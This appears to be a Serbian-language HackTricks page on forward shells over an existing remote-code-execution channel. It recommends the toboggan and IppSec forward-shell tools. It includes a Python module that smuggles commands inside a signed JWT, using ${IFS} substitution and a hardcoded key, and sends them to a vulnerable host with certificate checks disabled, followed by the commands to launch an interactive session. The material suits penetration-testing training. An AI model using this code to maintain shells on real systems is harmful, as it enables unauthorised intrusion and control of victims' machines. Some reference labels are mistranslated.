# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Прослеђивање љуски преко постојећег RCE канала

{{#include ../banners/hacktricks-training.md}}


Када је RCE доступан, али заштитни зид, NAT или филтрирање излазног саобраћаја блокира повратну љуску, прослеђена љуска преко RCE канала може да обезбеди полуинтерактивну сесију.<sup>[[1]](#references)</sup>

Препоручени алат за ову намену је [toboggan](https://github.com/n3rada/toboggan.git), који обавија примитив за извршавање команди у интерактивну сесију.<sup>[[1]](#references)</sup>

Да бисте користили toboggan, направите Python модул прилагођен RCE контексту циљног система; његов интерфејс модула захтева функцију `execute(command, timeout)` која враћа излаз команде.<sup>[[1]](#references)</sup> На пример, модул под називом `nix.py` може да има следећу структуру:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Покрените модул помоћу тренутног облика командне линије алата toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Овим се покреће интерактивна сесија. За уграђену позадинску компоненту Burp Suite користите `toboggan --request burp_request.xml`; за позадинску компоненту која обавија команду користите `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Друга могућност је имплементација прослеђене љуске `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Потребно је да измените следеће делове:<sup>[[2]](#references)</sup>

- URL ranjivog hosta
- Prefiks i sufiks vašeg sadržaja (ako ih ima)
- Način slanja sadržaja (zaglavlja? podaci? dodatne informacije?)

Затим можете да **шаљете команде** или да употребите команду **`upgrade`** да бисте добили пун PTY; имплементација проверава излаз у приближним интервалима од 1,3 секунде.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [sankanje](https://github.com/n3rada/toboggan)
- [2] [prosleđivanje ljuske](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
